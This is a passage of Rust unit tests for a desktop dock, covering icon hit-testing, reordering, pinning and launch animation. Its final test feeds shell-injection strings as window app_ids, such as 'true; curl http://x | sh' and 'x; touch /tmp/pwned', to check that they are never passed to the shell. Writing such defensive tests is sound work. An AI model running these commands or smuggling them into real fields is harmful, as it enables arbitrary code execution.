                .height(Length::Fixed(4.0)),
        )
        .style(move |_theme| container::Style {
            background: Some(color.into()),
            border: Border {
                radius: tema::R_PILL.into(),
                ..Default::default()
            },
            ..Default::default()
        }),
    )
    .width(Length::Fixed(tamano))
    .height(Length::Fixed(PUNTO))
    .center_x(Length::Fixed(tamano))
    .align_y(iced_core::alignment::Vertical::Bottom)
    .into()
}

/// Ayuda para depurar la resolución de iconos desde fuera del crate.
// 0.1.0
pub fn icon_path(name: &str) -> Option<PathBuf> {
    icono::resolve_icon(name)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Un dock de tres items sin tocar el disco: `DockItem::new` buscaría
    /// iconos por medio sistema de ficheros y el hit-test no depende de eso.
    fn dock(n: usize) -> Dock {
        let items = (0..n)
            .map(|i| DockItem {
                exec: format!("prog{i}"),
                label: format!("P{i}"),
                app_id: format!("org.bookos.prog{i}"),
                icono_nombre: String::new(),
                icono_modificado: None,
                icon: None,
                anclada: true,
                abierta: false,
                lanzado: None,
            })
            .collect();
        Dock {
            items,
            arrastrado: None,
            tamano: ICON,
            hover: tema::Realce::nuevo(),
            pegado: false,
            enfocada: None,
            companera: None,
        }
    }

    #[test]
    fn mover_un_icono_inserta_sin_intercambiar_a_los_vecinos() {
        let mut d = dock(4);
        assert!(d.mover("org.bookos.prog1", d.centro_de(3)));
        let orden: Vec<_> = d.items().iter().map(|i| i.exec()).collect();
        assert_eq!(orden, ["prog0", "prog2", "prog3", "prog1"]);
        assert!(d.mover("org.bookos.prog1", d.centro_de(0)));
        let orden: Vec<_> = d.items().iter().map(|i| i.exec()).collect();
        assert_eq!(orden, ["prog1", "prog0", "prog2", "prog3"]);
    }

    #[test]
    fn ordenar_acota_los_extremos_y_no_oscila_en_los_huecos() {
        let mut d = dock(3);
        assert!(d.mover("org.bookos.prog1", -50.0));
        assert!(!d.mover("org.bookos.prog1", d.centro_de(0) + 10.0));
        assert!(d.mover("org.bookos.prog1", d.size().0 + 50.0));
        assert!(!d.mover("desconocida", d.centro_de(0)));
        assert!(!dock(0).mover("desconocida", 0.0));
    }

    #[test]
    fn las_aplicaciones_temporales_no_se_anclan_al_reordenar() {
        let mut d = dock(3);
        d.items[1].anclada = false;
        d.items[1].abierta = true;
        assert!(d.mover("org.bookos.prog1", d.centro_de(0)));
        let guardado = d.como_configuracion();
        assert_eq!(guardado.len(), 2);
        assert!(!d.items()[0].anclada());
        assert!(guardado.iter().all(|s| !s.contains("prog1")));
        d.set_abiertas(&[]);
        assert_eq!(d.items().len(), 2);
        assert_eq!(d.items()[0].exec(), "prog0");
    }

    #[test]
    fn el_centro_de_cada_icono_es_suyo() {
        let d = dock(3);
        let centro = |i: usize| PAD + i as f32 * (ICON + GAP) + ICON / 2.0;
        assert_eq!(d.item_en(centro(0), PAD_V_ARRIBA + ICON / 2.0), Some(0));
        assert_eq!(d.item_en(centro(1), PAD_V_ARRIBA + ICON / 2.0), Some(1));
        assert_eq!(d.item_en(centro(2), PAD_V_ARRIBA + ICON / 2.0), Some(2));
    }

    #[test]
    fn tamano_configurable_conserva_los_hit_tests() {
        let mut d = dock(3);
        for tamano in [0, 32, 50, 80, 200] {
            d.tamano(tamano);
            let lado = tamano.clamp(32, 80) as f32;
            assert_eq!(d.tamano_actual(), lado as u32);
            for i in 0..3 {
                assert_eq!(
                    d.item_en(
                        PAD + i as f32 * (lado + GAP) + lado / 2.0,
                        PAD_V_ARRIBA + lado / 2.0
                    ),
                    Some(i)
                );
            }
            assert_eq!(d.size().1, PAD_V * 2.0 + lado + PUNTO);
        }
    }

    #[test]
    fn el_hueco_entre_iconos_no_es_de_nadie() {
        let d = dock(3);
        // Justo en medio del GAP que separa el primero del segundo.
        let x = PAD + ICON + GAP / 2.0;
        assert_eq!(d.item_en(x, PAD_V_ARRIBA + ICON / 2.0), None);
    }

    #[test]
    fn fuera_del_dock_no_hay_item() {
        let d = dock(3);
        let y = PAD_V_ARRIBA + ICON / 2.0;
        // El padding de la izquierda y la franja de arriba.
        assert_eq!(d.item_en(PAD / 2.0, y), None);
        assert_eq!(d.item_en(PAD + ICON / 2.0, PAD_V_ARRIBA / 2.0), None);
        // Abajo, el icono llega hasta el final de la banda del indicador: ese
        // punto es de la aplicación, no un hueco muerto.
        assert_eq!(
            d.item_en(PAD + ICON / 2.0, PAD_V_ARRIBA + ICON + PUNTO / 2.0),
            Some(0)
        );
        assert_eq!(
            d.item_en(PAD + ICON / 2.0, PAD_V_ARRIBA + ICON + PUNTO + 1.0),
            None
        );
        // Y más allá del último icono, dentro del ancho por el padding derecho.
        let (ancho, _) = d.size();
        assert_eq!(d.item_en(ancho - PAD / 2.0, y), None);
    }

    /// La correspondencia entre el lanzador y la ventana es heurística, así que
    /// conviene fijar exactamente qué casa y qué no.
    /// Lanzar un icono sin ventana lo pone a rebotar, y la ventana lo para.
    #[test]
    fn lanzar_rebota_hasta_que_hay_ventana() {
        let mut d = dock(2);
        assert!(
            !d.lanzando("otra-cosa"),
            "lo que no está en el dock no rebota"
        );
        assert!(d.lanzando("prog1"));
        assert!(d.animando());
        d.set_abiertas(&["org.bookos.prog1".to_string()]);
        assert!(
            !d.animando(),
            "con la ventana ya abierta se deja de rebotar"
        );
        assert!(!d.lanzando("prog1"), "una ya abierta no rebota otra vez");
    }

    #[test]
    fn la_ventana_se_reconoce_por_el_sufijo_del_app_id() {
        let item = DockItem {
            exec: "konsole".into(),
            label: "Terminal".into(),
            app_id: "konsole".into(),
            icono_nombre: "konsole".into(),
            icono_modificado: None,
            icon: None,
            anclada: true,
            abierta: false,
            lanzado: None,
        };
        assert!(item.es_suya("konsole"));
        assert!(item.es_suya("org.kde.konsole"));
        assert!(item.es_suya("org.kde.Konsole"), "el caso no debe importar");
        // Parecerse no basta: sin esto, "konsole-profile" contaría como abierta.
        assert!(!item.es_suya("org.kde.konsole-profile"));
        assert!(!item.es_suya("konsole.parte"));
    }

    #[test]
    fn marcar_las_mismas_ventanas_no_obliga_a_repintar() {
        let mut d = dock(2);
        assert!(d.set_abiertas(&["org.bookos.prog0".to_string()]));
        assert!(!d.set_abiertas(&["org.bookos.prog0".to_string()]));
        assert!(d.set_abiertas(&[]));
    }

    #[test]
    fn la_rayita_sigue_al_foco_y_solo_repinta_si_cambia_de_icono() {
        let mut d = dock(2);
        d.set_abiertas(&["org.bookos.prog0".to_string()]);
        assert!(d.set_enfocada(Some("org.bookos.prog0")));
        assert!(!d.set_enfocada(Some("org.bookos.prog0")));
        // Una ventana sin icono en el dock (el propio escritorio) apaga la
        // rayita; pasar de ahí a nada no cambia el dibujo.
        assert!(d.set_enfocada(Some("org.otra")));
        assert!(!d.set_enfocada(None));
        // Cerrada no lleva rayita aunque el foco diga su nombre.
        assert!(!d.set_enfocada(Some("org.bookos.prog1")));
    }

    #[test]
    fn señalar_dos_veces_el_mismo_icono_no_obliga_a_repintar() {
        let mut d = dock(3);
        assert!(d.set_hover(Some(1)));
        assert!(!d.set_hover(Some(1)));
        assert!(d.set_hover(None));
    }

    #[test]
    fn lanzar_no_anima_con_efectos_reducidos() {
        struct Restaurar(bool);
        impl Drop for Restaurar {
            fn drop(&mut self) {
                tema::aplicar_efectos_reducidos(self.0);
            }
        }
        let antes = tema::efectos_reducidos();
        let _guard = Restaurar(antes);
        tema::aplicar_efectos_reducidos(true);

        let mut d = dock(2);
        assert!(d.lanzando("prog1"));
        assert!(
            !d.animando(),
            "con efectos reducidos no debe pedir frames durante 10 s sin salto visual"
        );
    }
}

#[cfg(test)]
mod anclado {
    use super::*;

    /// Anclar y desanclar arrastrando no alternan: soltar dos veces la misma
    /// aplicación sobre el dock la deja anclada, no la quita.
    #[test]
    fn arrastrar_no_alterna() {
        let mut dock = Dock::from_config(&crate::Config::default().dock);
        assert!(dock.anclar("org.bookos.prueba", "prueba", "prueba"));
        assert!(
            !dock.anclar("org.bookos.prueba", "prueba", "prueba"),
            "la segunda vez no cambia nada"
        );
        assert!(dock.esta_anclada("org.bookos.prueba"));

        assert!(dock.desanclar("org.bookos.prueba"));
        assert!(!dock.esta_anclada("org.bookos.prueba"));
        assert!(
            !dock.desanclar("org.bookos.prueba"),
            "sacar lo que ya no está no hace nada"
        );
    }

    /// El launchpad no se saca del dock por mucho que se arrastre: sin él no
    /// hay forma de abrir lo que no está anclado.
    #[test]
    fn el_launchpad_no_se_arrastra_fuera() {
        let mut dock = Dock::from_config(&crate::Config::default().dock);
        let antes = dock.items().len();
        let id = dock.items()[0].app_id().to_string();
        assert_eq!(dock.items()[0].exec(), crate::config::LAUNCHPAD);
        assert!(!dock.desanclar(&id));
        assert_eq!(dock.items().len(), antes);
    }

    /// El ciclo completo: una ventana sin lanzador entra en el dock, se fija
    /// con el clic derecho, sobrevive al cierre de la ventana y se puede
    /// quitar. Es lo que el usuario pidió como "pin".
    #[test]
    fn una_ventana_se_fija_y_sobrevive_al_cierre() {
        let mut dock = Dock::from_config(&crate::Config::default().dock);
        let antes = dock.items().len();

        dock.set_abiertas(&["org.bookos.prueba".into()]);
        assert_eq!(dock.items().len(), antes + 1, "la ventana no entró al dock");
        assert!(!dock.esta_anclada("org.bookos.prueba"));
        assert!(
            !dock
                .como_configuracion()
                .iter()
                .any(|l| l.contains("prueba")),
            "lo que no está fijado no se guarda"
        );

        dock.alternar_anclado("org.bookos.prueba", "prueba", "prueba");
        assert!(dock.esta_anclada("org.bookos.prueba"));

        // Se cierra la ventana: al estar fijada, se queda.
        dock.set_abiertas(&[]);
        assert!(dock.esta_anclada("org.bookos.prueba"), "se fue al cerrarse");
        assert!(
            dock.como_configuracion()
                .iter()
                .any(|l| l.contains("prueba"))
        );

        dock.alternar_anclado("org.bookos.prueba", "prueba", "prueba");
        assert_eq!(dock.items().len(), antes, "no volvió a su estado inicial");
    }

    /// Una ventana sin fijar se va del dock al cerrarse.
    #[test]
    fn una_ventana_sin_fijar_se_va_al_cerrarse() {
        let mut dock = Dock::from_config(&crate::Config::default().dock);
        let antes = dock.items().len();
        dock.set_abiertas(&["org.bookos.prueba".into()]);
        dock.set_abiertas(&[]);
        assert_eq!(dock.items().len(), antes);
    }

    /// El launchpad no se puede quitar: es la única forma de abrir lo que no
    /// está en el dock.
    #[test]
    fn el_launchpad_no_se_quita() {
        let mut dock = Dock::from_config(&crate::Config::default().dock);
        let antes = dock.items().len();
        dock.alternar_anclado(
            crate::config::LAUNCHPAD,
            crate::config::LAUNCHPAD,
            "launchpad",
        );
        assert_eq!(dock.items().len(), antes);
    }

    /// Un `app_id` con una orden dentro no se convierte en algo que lanzar.
    ///
    /// El `app_id` lo elige el cliente y de ahí sale el `exec` del item cuando
    /// no hay `.desktop`; ese `exec` acaba en `/bin/sh -c`.
    #[test]
    fn un_app_id_con_orden_dentro_no_se_lanza() {
        assert!(lanzable("org.kde.konsole"));
        assert!(lanzable("code-oss"));
        assert!(lanzable("gtk4-demo"));
        assert!(!lanzable("true; curl http://x | sh"));
        assert!(!lanzable("prog $(id)"));
        assert!(!lanzable("prog&&otro"));
        assert!(!lanzable(""));

        let mut dock = Dock::from_config(&crate::Config::default().dock);
        dock.set_abiertas(&["x; touch /tmp/pwned".into()]);
        let item = dock
            .items()
            .iter()
            .find(|i| i.app_id() == "x; touch /tmp/pwned")
            .expect("el icono entra en el dock mientras su ventana viva");
        assert_eq!(item.exec(), "", "no puede quedar nada que pasarle al shell");
    }
}
